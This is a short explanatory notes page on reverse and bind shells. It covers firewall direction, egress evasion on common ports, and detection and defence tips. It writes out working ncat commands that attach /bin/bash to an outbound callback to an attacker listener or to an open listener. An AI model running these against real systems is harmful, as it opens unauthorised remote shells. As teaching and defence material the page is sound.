# Reverse Shell (and Bind Shell)

Two ways to get a command shell across a network. The difference is **who initiates the
connection** — which decides whether a firewall lets it through.

## Reverse shell — victim dials out
The *target* connects outbound to an attacker-controlled listener. Flips connection direction to
slip past **inbound** firewall rules.
```text
# attacker listens:
nc -lvnp <port>
# victim calls back with a shell attached:
ncat <listener-ip> <port> -e /bin/bash
```

## Bind shell — victim listens
The *target* opens a listener; the attacker connects **in** to it.
```text
# victim listens with shell attached:
ncat -lvnp <port> -e /bin/bash
# attacker connects:
ncat <victim-ip> <port>
```

## Which one works depends on the firewall
If a host firewall permits **only inbound port 22** and times out every other port both ways, a
naive reverse shell on an arbitrary port **fails** — a bind shell on an already-open port can
still work. Real attackers dodge egress rules by calling back on common allowed ports
(`443`, `22`) or tunnelling over SSH.

## Detection / defence
- Watch for unexpected listeners and outbound connections: `ss -tuln`, `lsof -i`, `netstat`
  (see **[Networking](Linux/Networking)**).
- Apply **egress filtering** and inspection, not just inbound port rules.
- Alert on shells spawned by network-facing services.

Reference: GTFOBins (`gtfobins.github.io`).
